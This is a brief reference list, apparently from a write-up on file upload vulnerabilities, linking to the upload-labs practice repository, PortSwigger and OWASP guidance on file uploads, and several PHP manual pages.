- [upload-labs GitHub](https://github.com/c0ny1/upload-labs)
- [PortSwigger: File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [PHP: move_uploaded_file](https://www.php.net/manual/en/function.move-uploaded-file.php)
- [PHP: pathinfo](https://www.php.net/manual/en/function.pathinfo.php)
- [PHP: imagecreatefromgif](https://www.php.net/manual/en/function.imagecreatefromgif.php)


